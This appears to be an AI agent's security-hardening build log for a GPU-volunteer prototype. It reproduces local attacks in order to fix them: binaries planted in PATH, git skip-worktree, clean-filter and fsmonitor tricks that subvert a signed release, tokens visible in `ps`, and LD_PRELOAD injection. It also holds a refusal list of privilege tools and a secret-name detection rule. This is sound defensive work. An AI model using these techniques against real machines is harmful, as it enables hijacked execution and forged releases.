**Honest limits.** An outage longer than 300 s (or past the job's deadline) still loses the result: the worker doesn't save it to disk to send after its own restart. If the rig's lease runs out during the outage, the coordinator gives the job to someone else and the worker reports the `409`. Software only; the "job" in the real-process run was a demo job made to take 6 s, and nothing ran on a GPU.

**What you learned**
1. **"Survives a restart" has two sides.** The coordinator kept its jobs because they're in the database. The rig's finished answer lived only in the worker's memory, and the worker gave up on the first failed connection.
2. **Retrying is only safe when repeating is harmless.** That's called *idempotent*: sending the same result twice gives the same outcome as once. The coordinator was already built that way, which is what makes this fix safe, including when the first try actually arrived and only the reply got lost.
3. **Not every error deserves a retry.** "Couldn't connect" usually means "try again soon". "You sent me something broken or oversized" means something is wrong, and retrying would just hide it. The fix tells those two apart.
4. **Back off, and stop.** Waits that grow (2, 4, 8, 16, 30 s) keep many rigs from hammering a coordinator that's just coming back up, and a hard limit (300 s, never past the job's deadline) means a rig doesn't hang forever on a coordinator that's really gone.
5. **A measurement that finds nothing is still worth writing down.** The operator views grow in a straight line and run inside SQLite, so they don't stall rigs. Now the next session doesn't have to wonder.

## 2026-12-12 — 0.5.161: operator tools open the same ledger as the coordinator (`tool-ledger-v1`, code audit eighty-seventh pass)

**Why this, this hour.** CI on 0.5.160 (`1bd04bc`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. Last hour left one concrete note: `python -m app.workers enroll` doesn't read `DATABASE_PATH`. This hour checked whether that was just a surprise or something worse, and whether the other tools had it too.

**The problem, in plain words.** The coordinator opens the ledger named by `DATABASE_PATH` (from the shell or `.env`). Eight operator tools (`workers`, `incident`, `backup`, `rewards`, `ledger_copy`, `ledger_format`, `review`, `vouches`) ignored that and always opened `./data/prototype.sqlite3` unless given `--db`. Last hour called this a "safe failure" because a missing file gives "database not found". That's only true while nothing sits at the default path. If you ever ran the Quick start (which makes `./data/prototype.sqlite3`) and later moved the real ledger somewhere else, the tools found the old file and worked on it. Shown on 0.5.160 from the command line:

```
$ DATABASE_PATH=./srv/ledger.sqlite3 python -m app.incident pause --reason 'leaked key'
PAUSED at 1797059925. No jobs handed out or created, no new rigs. ...
  srv/ledger.sqlite3 paused?      False   <- the one the coordinator serves
  data/prototype.sqlite3 paused?  True    <- an old file nobody serves
```

In an incident, that's the worst kind of bug: the tool says "PAUSED", you relax, and the real coordinator keeps handing out work. The same slip let `workers enroll` make a code the coordinator never heard of (the rig's first run fails with "unknown code"), `rewards report` count points from the wrong file, and `backup restore` put a backup where no coordinator reads it.

**What shipped**
- `app/config.py`: one helper, `tool_ledger_path()`, used by all eight tools. It picks the ledger the way the coordinator does: `--db` if you gave it, else `DATABASE_PATH` (your shell's value first, then `.env`), else `./data/prototype.sqlite3`.
- Tools that **change** a ledger (`incident pause`/`resume`, `workers enroll`/`revoke`, `backup make`/`restore`, `rewards report`, `ledger_copy export`) print one line on stderr when you left out `--db`:
  `ledger: srv/ledger.sqlite3 (from DATABASE_PATH, as the coordinator uses; --db to use another file)`. When you named the file yourself, nothing extra is printed.
- "database not found" now says where the path came from (DATABASE_PATH or the default) and what to do.
- Every `--db` in `--help` now says what the default is.
- `practice_ledger` still requires `--db` every time, on purpose (it must never touch the real ledger by default).
- Docs: prototype README (new section), incident plan (a note under the pause commands), USER_TODO (a "good to know"), TASKS, ROADMAP, changelog; version 0.5.161.

**Proof**
- **Same command-line run on 0.5.161:**
  ```
  ledger: srv/ledger.sqlite3 (from DATABASE_PATH, as the coordinator uses; --db to use another file)
  PAUSED at 1797059926. ...
    srv/ledger.sqlite3 paused?      True
    data/prototype.sqlite3 paused?  False
  ```
- New `tests/test_tool_ledger.py`: **28 tests, 27 fail on 0.5.160.** The one that passes there is a guard (`--db` still wins over `DATABASE_PATH`). They cover: the pause and the enrollment code landing in the right file; `DATABASE_PATH` from `.env`; the shell beating `.env` (like the coordinator); the old default when nothing is set; all ten tool commands looking at `DATABASE_PATH` and never touching or creating the old file; the restore target; every `--db` help line; and no tool hard-coding the default path again.
- **Broke the fix on purpose 8 ways: 8 of 8 caught** (ignore `DATABASE_PATH`, skip `.env`, print the note even with `--db`, drop the source from "not found", hard-code `workers` again, leave `restore` on the old path, silence `incident`, label the source wrong).
- The 60 existing test files that drive these tools, plus the `--help` and docs-commands checks: 1,190 passed.
- Lint (ruff): no new warnings in the changed files (the same older ones as before).
- **Full suite (one process, umask 022, `ulimit -n 1024`): 4,318 passed, 4 skipped, 1 failed** (10 m 14 s; 4,291 before + the 28 new ones). The one failure, `test_card_lock_tools.py::test_gpu_run_holds_every_card...`, also fails on 0.5.160 on this machine and is about how I set the machine up, not this change: my venv's `python` is a symlink, `gpu_run` follows symlinks to find the real program (`gpu_run.py` line 253), so the test's child ran the system Python, which had no packages. With the packages installed for the real interpreter, that file's 19 tests and the 28 new ones pass (47 passed).

**Also noticed, not changed (for a later hour).** The failure above points at something real: `python -m app.gpu_run` run with a venv's `python` as the program runs the interpreter the symlink points to, *outside* the venv, so the rig's packages are missing. For `llama-cli` (a real file) it doesn't matter; for a Python test script on a rig set up with a venv it would. Worth a look before Phase 3 on the rig.

**Honest limits.** A relative `DATABASE_PATH` like `./srv/ledger.sqlite3` is read from the folder you run the command in, exactly as for the coordinator, so run both from `prototype/` (or use a full path). The tools still can't ask a *running* coordinator which file it has open; the `ledger:` line is there so you can check with your own eyes. Software only; nothing ran on a GPU.

**What you learned**
1. **Two programs, one setting, two answers.** The coordinator read `DATABASE_PATH`; the tools that manage it didn't. Each was fine alone. The bug was in the gap between them. The fix is to make both ask one shared function, so they can't drift apart again.
2. **"Safe failure" depends on what else is on disk.** "File not found" is harmless. "Found a *different* file with the same name" is not, because the tool succeeds at the wrong thing. Last hour's note called it safe; testing with an old file still in place showed it wasn't.
3. **Say what you touched.** One line (`ledger: <file>`) turns a silent assumption into something you can check in a second, which matters most in a stressful moment like an incident.
4. **Precedence order.** When a value can come from several places, pick one order and use it everywhere: here, the command line beats the shell, the shell beats `.env`, and `.env` beats the built-in default. That's the same order most tools use, so it's what people expect.
5. **A follow-up note is a lead, not a verdict.** The note said "surprise, but safe". Checking it properly found the dangerous case.

## 2026-12-12 — 0.5.162: the test recorder runs a linked program the way it was written (`run-link-v1`, code audit eighty-eighth pass)

**Why this, this hour.** CI on 0.5.161 (`406895c`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. Last hour left one concrete note: `python -m app.gpu_run` follows links, so a venv's `python` runs *outside* the venv. This hour checked it and fixed it before Phase 3 on the rig.

**The problem, in plain words.** A Python "venv" (a private box of packages for one project) works through a trick: its `bin/python` is just a link to the system's Python, and Python figures out "I'm in a venv" by looking for a `pyvenv.cfg` file next to *the name it was started by*. `gpu_run` followed the link to the real file and started it under the real name, so Python never saw the venv. Shown on 0.5.161 on this cloud machine with a real venv:

```
argv[0] recorded: /usr/local/bin/python3.13
stdout: prefix /usr/local
stderr: ModuleNotFoundError: No module named 'fastapi'
```

While in there I found a second, related hole: `gpu_run` refuses `sudo`, `su`, `doas`, `pkexec` and `runuser`, but only by the name you typed. A link called `./my-test` that leads to `sudo` was started anyway.

**What shipped**
- `app/gpu_run.py`: the real file behind the link is still what gets hashed and what the kernel starts (`Popen(..., executable=<real file>)`), but it's handed the path you wrote as its own name. So the hash always describes the file that ran, and a venv's Python finds its venv.
- The report keeps both: `command.argv[0]` is the path as written (made a full path, links not followed), and a new `command.program` is the real file. Format stays `bnh-gpu-run/1`; `phase3_check` reads old and new reports the same.
- The link is followed once. Repointing it mid-run (before or after the hash) doesn't change what runs.
- A link whose real file is a privilege tool is refused, naming both: `refusing to run my-test: it leads to sudo, and this tool never uses elevated privileges.`
- Docs: prototype README (new section), module help text, TASKS, ROADMAP, changelog; version 0.5.162.

**Proof**
- **Same run on 0.5.162:** `argv[0]` is the venv's `bin/python`, `sys.prefix` is the venv, `fastapi ok`.
- New `tests/test_gpu_run_links.py`: **14 tests, all 14 fail on 0.5.161.** A tiny venv is built inside the test with a module only it has; the file that really ran is read from Linux's `/proc/self/exe` and must equal the hashed one; the link is repointed just before and just after hashing; relative links; a plain file unchanged; links to each of the five privilege tools and a two-link chain refused before anything runs; the command line writes no report.
- **Broke the fix on purpose 11 ways: 11 of 11 caught.** Honest note: the first round caught 10. The miss was "hash through the link instead of the file it led to", which only matters if someone repoints the link in the split second between following it and hashing. A second race test (repoint *before* hashing) now catches it.
- `tests/test_card_lock_tools.py`, which failed under a venv last hour for exactly this reason, now passes in a venv.
- Lint (ruff): both changed files clean.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,333 passed, 4 skipped, 0 failed (11 m 40 s; 4,319 before + the 14 new ones).** Run on a frozen copy of the repo so the doc edits couldn't disturb it; the 21 test files that read the docs were re-run on the edited docs afterwards: 569 passed, 2 skipped.

**Also checked, not changed.** The AI-job runner (`llm_runner`) starts the configured `llama-cli` path as given, without following links first, so it never had this problem.

**Honest limits.** A renamed *copy* of `sudo` (not a link) is still only caught by its name. A program that asks Linux for its own file (`/proc/self/exe`) instead of its name still sees the real file. Software only; nothing ran on a GPU.

**What you learned**
1. **A link is a signpost, not the place.** `ln -s` makes a file that just says "go over there". Most programs don't care which way you arrived, but some (Python venvs, "multi-call" tools like busybox) look at the name they were started by to decide how to behave.
2. **Separate "what runs" from "what it's called".** Linux lets you start one file while giving it a different name (`argv[0]`). That let us keep the safety property (the hashed file is the file that runs) *and* fix the venv.
3. **Check a race by forcing it.** "Someone swaps the link at the worst moment" is hard to hit by chance, so the test swaps it on purpose inside the hashing step, once before and once after.
4. **A block list must check the real thing, not the label.** Refusing `sudo` by its typed name is like a bouncer checking only the name on the shirt. Following the link to the real file closes that, though a renamed copy still gets through, which is why it's written down as a limit.
5. **A failing test can be a clue about the code, not just the test setup.** Last hour's one failure looked like "my machine is set up oddly". Taking it seriously found a real bug a rig owner would have hit.

## 2026-12-12 — 0.5.163: AI jobs find llama-cli and the model when the paths are relative (`run-paths-v1`, code audit eighty-ninth pass)

**Why this, this hour.** CI on 0.5.162 (`6434ae7`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, and last hour left no open lead. Last hour's fix was about *how* `gpu_run` starts a program, so this hour asked the same question of the other place that starts one: the worker running `llama-cli` for an AI job.

**The problem, in plain words.** Since `llm-run-v1` the worker starts llama-cli *inside* a fresh private folder (so the prompt file there can be private). But it handed llama-cli the program and model paths exactly as you set them. A path like `./models/x.gguf` means "starting from the folder you're in", and llama-cli is in the private folder, where there's nothing. Shown on 0.5.162 with a fake llama-cli that, like the real one, has to open its model:

```
MODEL_DIR=./models   (the Quick start line and .env.example)
  available():  True, "1 model(s) ready"   <- hashed the right file
  every job:    llama-cli exited 1         <- llama-cli looked in the private folder
LLAMA_CLI=bin/llama-cli:   could not start llama-cli (No such file or directory)
LLAMA_CLI=llama-cli:       checked ./llama-cli, ran a different llama-cli from PATH
```

The last one is the security side: `run_files` (0.5.137) checks that nobody else can change the program, but it checked the file in the worker's folder while the start looked the bare name up on `PATH`. A test puts the other `llama-cli` in a folder anyone can write; on 0.5.162 that one ran.

None of the existing llama-cli tests saw this because they all use full paths, and their fake llama-cli never opens the model file.

**What shipped**
- `app/tasks.py`: `LlmGenerateTask` makes the program and model paths full from the worker's own folder *before* checking, hashing and running them, so all three use the same file. Links are not followed (last hour's rule: run the name as written).
- `app/llm_runner.py`: the runner does the same itself, and never looks a bare name up on `PATH`, so any future caller gets it right too.
- `.env.example`: one comment saying relative paths count from the folder you start the worker in.
- Docs: prototype README (new section), TASKS, ROADMAP, changelog and status line; version 0.5.163.

**Proof**
- New `tests/test_run_paths.py`: **11 tests, 9 fail on 0.5.162.** The 2 that pass there are guards (a missing model is still refused before running; the fake really fails when its model isn't where it was told, so this file can catch the old bug). The fake records which program ran and the hash of the model it actually opened.
- **Broke the fix on purpose 9 ways: 8 of 8 that touch the fix caught** (each of the four "make it full" steps removed, links followed instead in either place, a bare name looked up on `PATH` again, the private folder dropped). The ninth (falling back to `PATH` when `LLAMA_CLI` names a missing file) changed nothing in these tests; that's older behaviour this change doesn't touch.
- The llama-cli, task, run-files, payload, repeat-check, card-lock, stop and `gpu_run` test files: 312 passed.
- Lint (ruff): the three changed files clean.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,344 passed, 4 skipped, 0 failed (11 m 27 s; 4,333 before + the 11 new ones).** Run on a frozen copy of the repo; the 26 test files that read the docs were re-run on the finished docs afterwards: 751 passed, 2 skipped.

**Honest limits.** Fake llama-cli only; nothing ran on a GPU. Relative paths are read from the folder the worker was started in, so a cron line or service must start it from `prototype/` (or use full paths), the same as the coordinator's `DATABASE_PATH`.

**What you learned**
1. **"Relative" means relative to *where you're standing*.** `./models` isn't an address, it's directions ("from here, go into models"). Give those directions to a program standing somewhere else and they lead nowhere.
2. **Change the folder, fix the directions.** Moving llama-cli into a private folder was a good security change, but it quietly changed what every relative path meant. Turning directions into full addresses *before* the move is the standard fix.
3. **A fake that never touches the file can't catch a wrong path.** All the old tests passed because the pretend llama-cli never opened the model. The new fake must open and hash it, and one test checks that it really fails when the file isn't there.
4. **Check and use the same thing.** The safety check looked at `./llama-cli`; the start ran `llama-cli` from `PATH`. Same name, possibly different file. The fix pins one full path and uses it for the check, the hash and the run.
5. **Look next door.** Last hour's bug was in how one tool starts a program; the same question asked of the other launcher found a bigger one.

## 2026-12-12 — 0.5.164: the rig inventory and volunteer probe only run safe copies of `lspci`, `vulkaninfo` and `uname` (`tool-path-v1`, code audit ninetieth pass)

**Why this, this hour.** CI on 0.5.163 (`a2849cc`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. The last two hours asked "which file really runs?" of `gpu_run` and of the AI-job runner. This hour asked it of the last two tools that start a program by name: the rig inventory and the volunteer probe on /contribute.

**The problem, in plain words.** When you type a command name, Linux walks the folders listed in `PATH` and runs the first file with that name. The inventory and probe did the same with your `PATH`, unchecked. Shown on 0.5.163 on this cloud machine, with fakes that print a marker:

```
PATH=.:/usr/bin:/bin          vulkaninfo -> PLANTED-RAN-AS-root   (file in the folder I was standing in)
PATH=/usr/bin:/bin:           vulkaninfo -> PLANTED-RAN-AS-root   (trailing ":" means "here" too)
PATH=<folder anyone can write>:/usr/bin:/bin   lspci -> PLANTED-RAN-AS-root
```

On a rig that account holds the worker key, and a faked inventory is faked Phase 3 evidence.

**What shipped**
- `app/hw_inventory.py`: a new `find_program` searches only absolute `PATH` entries and uses a copy only when `run-files-v1` (0.5.137's check for llama-cli) finds nothing wrong with it: owned by you or root, nobody else can change it or the folders above it. A bad copy is skipped, and the next safe one runs. The program is handed only the absolute `PATH` entries.
- The inventory's `commands` entries now say which file ran (`program`) and list every copy passed over and why (`skipped`); each also becomes a warning finding. If every copy was passed over it says that, not "isn't installed".
- `app/gpu_probe.py`: the probe's `reason` names the copies it passed over.
- Docs: prototype README (new section), TASKS (the code-audit list also gets the eighty-ninth pass it was missing), ROADMAP, changelog and status line; version 0.5.164.

**Proof**
- New `tests/test_tool_path.py`: **19 tests, 18 fail on 0.5.163.** The one that passes there is a guard: a fake in a safe folder really runs, so "the planted one never ran" means something. One test runs the probe as a real process from a folder holding a planted `vulkaninfo` with a trailing `:` in `PATH`.
- **Broke the fix on purpose 9 ways: 9 of 9 caught.** Honest note: the first round caught 8. The miss was "drop the per-copy warnings from the findings", because the summary warning still said "passed over". The test now requires the passed-over file's own path, and a new test checks the warning when a safe copy did run.
- The inventory, probe, rig-report, Phase 3 check and tester-form tests: 757 passed (before the extra test).
- Lint (ruff): the new test file clean; the 3 warnings in `hw_inventory.py` and `gpu_probe.py` were there before this change.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,363 passed, 4 skipped, 0 failed (12 m 34 s; 4,344 before + the 19 new ones).** Run on a frozen copy of the repo; the 26 test files that read the docs were re-run on the finished docs afterwards: 741 passed, 2 skipped.

**Honest limits.** Guards against other accounts and the folder you're standing in, not root or anything already running as you. Linux only, like the inventory. Nothing ran on a GPU.

**What you learned**
1. **`PATH` is a search order, not a single place.** Typing `lspci` means "check these folders, in this order, and run the first `lspci` you find". Whoever can put a file early in that list decides what runs.
2. **An empty spot in `PATH` means "right here".** `/usr/bin:/bin:` looks harmless, but the empty bit after the last `:` means "the folder I'm standing in", exactly like `.`. It's usually made by accident: `PATH=$PATH:$EXTRA` with `EXTRA` empty.
3. **Reuse the check you already trust.** The rule for "is this file safe to run?" was already written and tested for llama-cli. Using the same rule here means one definition of "safe" across the project.
4. **Skip, don't stop.** A bad copy early in `PATH` is skipped and reported, and the good copy in `/usr/bin` still runs, so a messy `PATH` doesn't stop a volunteer from getting a result, but the report tells them what to fix.
5. **A test that can pass for the wrong reason isn't finished.** The first findings test passed even with the key warning removed, because another line happened to contain the same words. Breaking the code on purpose is what showed that.

## 2026-12-12 — 0.5.165: CI fix — the PATH-safety test no longer depends on what the machine has installed

**What was wrong.** PR #5's `test` check failed on GitHub (twice, push and pull request): **1 failed, 4,360 passed.** The failing test was one added last session, `test_inventory_names_what_was_passed_over_and_what_ran` in `tests/test_tool_path.py`. It plants an `lspci` in a folder anyone can write, puts that folder first on `PATH` followed by `/usr/bin:/bin`, and expects the report to say "no safe `lspci` was found". The cloud session that wrote it has no `lspci` installed, so the test passed there. GitHub's Ubuntu runners do have a real `/usr/bin/lspci`, so the inventory correctly skipped the planted copy, ran the real one, and the test's expectation ("nothing ran") was wrong for that machine. The app code was right; the test was not hermetic.

**The fix (test only, no app code changed).** The test now builds its own `PATH`: the shared folder plus a private folder holding only a link to the real `uname`. Nothing else on the machine can be found, so the result is the same everywhere. The `uname` check now expects that link (links to system programs were already allowed by `run-files-v1`).

**Proof**
- Reproduced the CI failure here: put a fake root-owned `lspci` in `/usr/bin`, ran the old test → **the same assertion failed** (`assert (True is False)` at the `available` check). With the fix → **19 of 19 passed.** Removed the fake `lspci` afterwards.
- With that fake `lspci` still in place, every test file that mentions `lspci` or `vulkaninfo`: **108 passed**, so no other test has the same hidden assumption.
- Full suite (one process, fresh container): **4,363 passed, 4 skipped, 0 failed** (12 m 17 s; same count as last session, the fixed test replaced the broken one). The tests that read the docs were re-run on the finished docs afterwards: **21 files, 528 passed, 2 skipped**.

**What you learned**
1. **"Works on my machine" is a real bug class.** A test can quietly depend on what happens to be installed. Here, "no `lspci` exists" was true in the cloud session and false on GitHub's runner.
2. **Make tests bring their own world.** Instead of trusting the machine's `/usr/bin`, the test now builds a tiny `PATH` holding only what it needs, so the answer can't change between computers.
3. **Reproduce before you fix.** Planting a fake `lspci` locally made the GitHub failure happen here too, which proves the fix addresses the real cause and not a guess.
4. **CI is the second opinion.** The test passed 19/19 locally last session; only running on a different computer (GitHub's) exposed the assumption. That's exactly why the PR runs CI before anything reaches main.

## 2026-12-12 — 0.5.166: a signed release matches its commit byte for byte, and only a safe `git` runs (`release-git-v1`, code audit ninety-first pass)

**Why this, this hour.** CI on 0.5.165 (`fac9354`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. The last three hours asked "which file really runs?" of `gpu_run`, the AI-job runner and the rig tools. One tool was left that starts a program by name: `python -m app.release make` runs `git`. Asking the question there found a bigger problem behind it.

**The problem, in plain words.** `release make` writes "these files, with these fingerprints, are commit X", and signers sign that. To check the folder matched commit X it asked `git status`, and it ran whichever `git` your PATH found first. Shown on 0.5.165 on this cloud machine:

```
PATH=.:/usr/bin:/bin, planted ./git            -> planted git ran (as the signer)
git update-index --skip-worktree a.txt; edit   -> release made: a.txt size 10 ("EVIL-EDIT"), commit ae31b1ef (where a.txt is "hi")
git update-index --assume-unchanged; edit      -> same
clean filter in .git/config, edit "hi" -> "HI" -> filter program ran, release made with "HI" under commit f8dcae22
core.fsmonitor hook in .git/config             -> hook ran during git status
```

**What shipped**
- `app/release.py`: `git` is found with the same rule as the rig tools (`tool-path-v1`: only absolute PATH entries, a copy that passes `run-files-v1`); copies passed over are printed as notes. It runs with no `GIT_*` variables, with `core.fsmonitor=false`, and is only asked for data (`rev-parse`, `ls-tree`, `ls-files -s`), never `git status`.
- Each committed file is read once and hashed two ways: sha256 for the manifest, and git's own name for the file (its blob id), which must equal the commit's. A file edited, missing, staged but not committed (an unfinished merge too), reached through a linked folder, or a submodule is refused, and the message names each file.
- Docs: prototype README (new section, and the release section), the module's own notes, TASKS (code-audit list), ROADMAP, changelog; version 0.5.166.

**Proof**
- New `tests/test_release_git.py`: **23 tests, 21 fail on 0.5.165.** Honest split: 14 fail because of a real hole above; 7 fail only because the old code refused the case with a vaguer message that didn't name the file. The 2 that pass are guards (an honest release equals `git show HEAD:<file>` byte for byte; a subfolder lists only itself).
- **Broke the fix on purpose 13 ways: 13 of 13 caught.** Honest note: the first round caught 12. The miss was "ignore the merge stage"; a new test makes a modify/delete merge conflict, where the file on disk is exactly HEAD's but the merge isn't finished.
- Every test builds its own PATH (a private folder with a link to the real git), the lesson from last hour's CI failure.
- Release tests (old and new): 121 passed, 1 skipped (the real-folder test skips while the working tree has changes).
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,387 passed, 3 skipped, 0 failed (13 m 11 s; 4,363 before + the 23 new ones + the real-folder release test, which now runs on a committed tree).**

**Honest limits.** Guards against other accounts, the folder you're standing in, settings inside the repo and leftover environment variables, not root or anything already running as you. It proves the release equals the commit, not that the commit is the one on GitHub; signers still check the commit id. No real release has been signed yet (choosing signers is your step). Nothing ran on a GPU.

**What you learned**
1. **`git status` is an opinion, not a measurement.** It answers "has anything changed that I'm watching?" and git can be told to stop watching a file (`skip-worktree`, `assume-unchanged`). Comparing the actual bytes with the commit is a measurement.
2. **Git names a file by its content.** A file's git id is a hash of `blob <size>` plus its bytes. Hash the file on disk the same way and you can compare it with the commit directly, without trusting the index.
3. **A repository can carry programs.** Settings in `.git/config` like a clean filter or an fsmonitor hook are commands that git runs for you. Asking git only for data (`ls-tree`, `rev-parse`) avoids starting them.
4. **Environment variables travel.** `GIT_DIR` left over in a terminal points every git command at another repository. A tool that signs things should start from a clean slate.
5. **Look next door, again.** Three hours of "which program runs?" led to the last tool that starts one, and there the bigger question was "is what we sign really what we say it is?"

## 2026-12-12 — 0.5.167: secrets never go on a command line (`cmdline-secret-v1`, code audit ninety-second pass)

**Why this, this hour.** CI on 0.5.166 (`247f827`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. The last passes asked "who else on the machine can *change* what a rig runs?". This one asked the simpler question next door: what can they just *read*?

**The problem, in plain words.** On Linux, any account can list every running program together with the words it was started with (`ps`). Shown on 0.5.166 on this cloud machine, with the Quick start's own commands pointed at a coordinator that never answers, and the `nobody` account running `ps`:

```
root  824 python demo_worker.py --url http://127.0.0.1:8765 --worker-id rig-gpu0 --enrollment-code bnhe_SECRET-ONE-TIME-CODE ...
root  825 curl -s -m 5 http://127.0.0.1:8765/v1/ledger -H X-Operator-Token: op_SECRET-OPERATOR-TOKEN
```

The one-time code works once, so whoever sends it first takes the rig's place (under your friend's owner label) and the real rig is told "already used". The operator token is the master key.

**What shipped**
- `demo_worker.py`: the code typed after `--enrollment-code` is refused before anything is sent or saved (and the message never repeats it). The code now comes from `BNH_ENROLLMENT_CODE` (in front of the command or in `.env`; a program's environment is readable only by its own account and root), or `--enrollment-code -` asks for it (no echo on a terminal; one line, at most 200 characters; only asked when the rig has no key yet).
- Docs: the Quick start, the practice-ledger example and the incident plan now pipe the token into curl: `printf 'X-Operator-Token: %s\n' "$OPERATOR_TOKEN" | curl -s -H @- ...`. Prototype README (new section), USER_TODO (what to tell a friend), TASKS, ROADMAP, changelog and status line; version 0.5.167.
- Three older tests that started the worker with the code on its command line now pass it in the environment.

**Proof**
- New `tests/test_cmdline_secret.py`: **20 tests, 15 fail on 0.5.166.** The 5 that pass there are guards: the environment way already worked (two tests start a real worker and read its `/proc` entries: no code in the command line, and the command line is open to everyone while the environment isn't), a rig with a saved key never reads standard input, and the doc scan really catches the old lines. One root-only test uses the real `nobody` account: it sees the worker in `ps` but not the code, and is refused its environment.
- A scan of every doc, GitHub workflow and the worker's own notes finds no token given to curl as an argument and no code after `--enrollment-code` (the build log is history, so it's skipped).
- **Broke the fix on purpose 10 ways: 10 of 10 caught** (check moved after the first network call, check removed, no trimming, no length limit, environment beating `-`, standard input read even with a saved key, echo on a terminal, the code repeated in the refusal, environment not trimmed, the old "pass --enrollment-code" hint).
- The Quick start still runs word for word (real coordinator, real worker, real curl); quick start, `--help`, docs-commands, first-contact, card-lock, worker-lock and new tests: 157 passed.
- Lint (ruff): the new test file clean; the one warning in `demo_worker.py` (import order) was there before.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,406 passed, 4 skipped, 0 failed (10 m 14 s; 4,387 + 3 skipped before, + the 20 new ones; the extra skip is the real-folder release test, which skips on a frozen copy with uncommitted changes).** Run on a frozen copy of the repo; the 28 test files that read the docs were re-run on the finished docs afterwards: 765 passed, 2 skipped.

**Honest limits.** A code already typed on a command line has already been shown; the refusal teaches the habit, and its message says to use the code right away (it works once) and to tell you if it was already used. Typing the code in front of the command leaves it in that person's own shell history (only they can read it); `--enrollment-code -` avoids even that. Root and anything running as the same account can still read the environment. Nothing ran on a GPU.

**What you learned**
1. **A command line is public on a shared machine.** Anything typed after a program's name shows up in `ps` for every account, for as long as the program runs. Passwords, tokens and codes don't belong there.
2. **The environment is private, the command line isn't.** `NAME=value program` hands the value to the program in its environment, which Linux shows only to the same account and root. Same convenience, different audience.
3. **Pipes beat arguments for secrets.** `printf ... | curl -H @-` gives curl the header through a pipe. `printf` is built into the shell, so no separate program ever holds the token as an argument.
4. **"Works once" makes speed the attack.** A one-time code isn't stolen by copying it later; it's stolen by using it first. That's why the fix stops before anything is sent, and why the advice is "use it right away".
5. **Fix the docs, then guard them.** The leak came from our own Quick start. A scan in the tests means the next doc can't quietly bring the habit back.

## 2026-12-12 — 0.5.168: a recorded test only gets what it should from your shell (`run-env-v1`, code audit ninety-third pass)

**Why this, this hour.** CI on 0.5.167 (`91a0f61`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. Last hour moved the one-time code off the command line and into the environment. The question next door: which programs *inherit* that environment? llama-cli already gets an allow-list and the rig inventory a bare one. `python -m app.gpu_run`, the Phase 3 test recorder, gave the program under test everything.

**The problem, in plain words.** Shown on 0.5.167 on this cloud machine, recording `/usr/bin/env` as the "test":

```
OPERATOR_TOKEN exported in the shell            -> token in the report (output.stdout_tail)
--env BNH_ENROLLMENT_CODE=bnhe_...              -> accepted, saved in command.env
LD_PRELOAD=/usr/lib/.../libc.so.6 in the shell  -> loaded into the program, not in the report
GGML_VK_VISIBLE_DEVICES=1 in the shell          -> decides the card, not in the report
```

A `gpu_run` report is made to be shared as Phase 3 evidence, so a secret in it is a secret handed out. And a report that says "these are exactly the files that ran" is wrong if the loader added one.

**What shipped**
- `app/settings_names.py`: `looks_secret(name)`, the one "looks like a secret" rule (TOKEN, SECRET, PASS, KEY, CREDENTIAL, AUTH, COOKIE, CODE). `gpu_run` had its own copy without CODE; `llm_runner` had a third copy. Both now use the shared one.
- `app/gpu_run.py`: the test program gets your environment minus secret-looking variables (their names, never values, go in `command.held_back_env`, the project's own first). `LD_PRELOAD`/`LD_AUDIT` are refused, in the shell or as `--env`, before any card is locked or anything runs (an empty one is just dropped). Inherited settings that change what runs (`LD_*`, `VK_*`, `GGML_*`, `MESA_*`, `RADV_*`, `HIP_*`, `ROCR_*`, `PYTHON*`, ...) are recorded with their values in `command.inherited_settings`, bounded and redacted like the rest. Two new findings say what was held back and what was recorded.
- Docs: prototype README (new section and the recorder paragraph), the module's own notes, TASKS (code-audit list), ROADMAP, changelog; version 0.5.168.

**Proof**
- New `tests/test_run_env.py`: **41 tests.** On 0.5.167, with a small shim that feeds each test's environment in (the `ambient` hook is new), **38 fail and 3 pass**. Honest split: about 13 fail because of a real hole above; the rest fail because the new report fields or the shared helper don't exist there. The 3 that pass are guards (names the old rule already refused: OPERATOR_TOKEN, SUBMITTER_TOKEN, HF_TOKEN).
- **Broke the fix on purpose 19 ways: 19 of 19 caught** (secrets passed on, the old rule without CODE, the check skipped in `run()`, the loader check removed, LD_AUDIT forgotten, `--env LD_PRELOAD` allowed, an empty one passed on or refused, `--env` recorded twice, no caps, no text cleanup, project secrets not first, either finding removed, settings left out of the report, the PYTHON prefix dropped, llama-cli's filter removed, every name on screen).
- An honest note from the first test run: this cloud machine has 88 secret-looking variables (every `CLAUDE_CODE_*` contains CODE), which pushed `OPERATOR_TOKEN` off the 64-name list and made the screen line a wall of names. Now the project's own secrets come first and the screen shows 8 names plus "and N more".
- Existing recorder tests (`test_gpu_run.py`, `test_gpu_run_links.py`): 70 passed, unchanged.
- **Full suite (one process, umask 022, `ulimit -n 1024`): 4,447 passed, 4 skipped, 0 failed (13 m 49 s; 4,406 before + the 41 new ones).** Lint (ruff) on the changed files: clean (one older warning in `settings_names.py` left as it was).

**Honest limits.** It keeps secrets out of a shareable report and refuses code the report can't name; it doesn't stop a program you chose to run from reading your own files (it runs as you). `/etc/ld.so.preload` and libraries a program finds through its own `RPATH` aren't hashed. A test that really needs a secret (a download token) can't get one: download first, then record. Nothing ran on a GPU.

**What you learned**
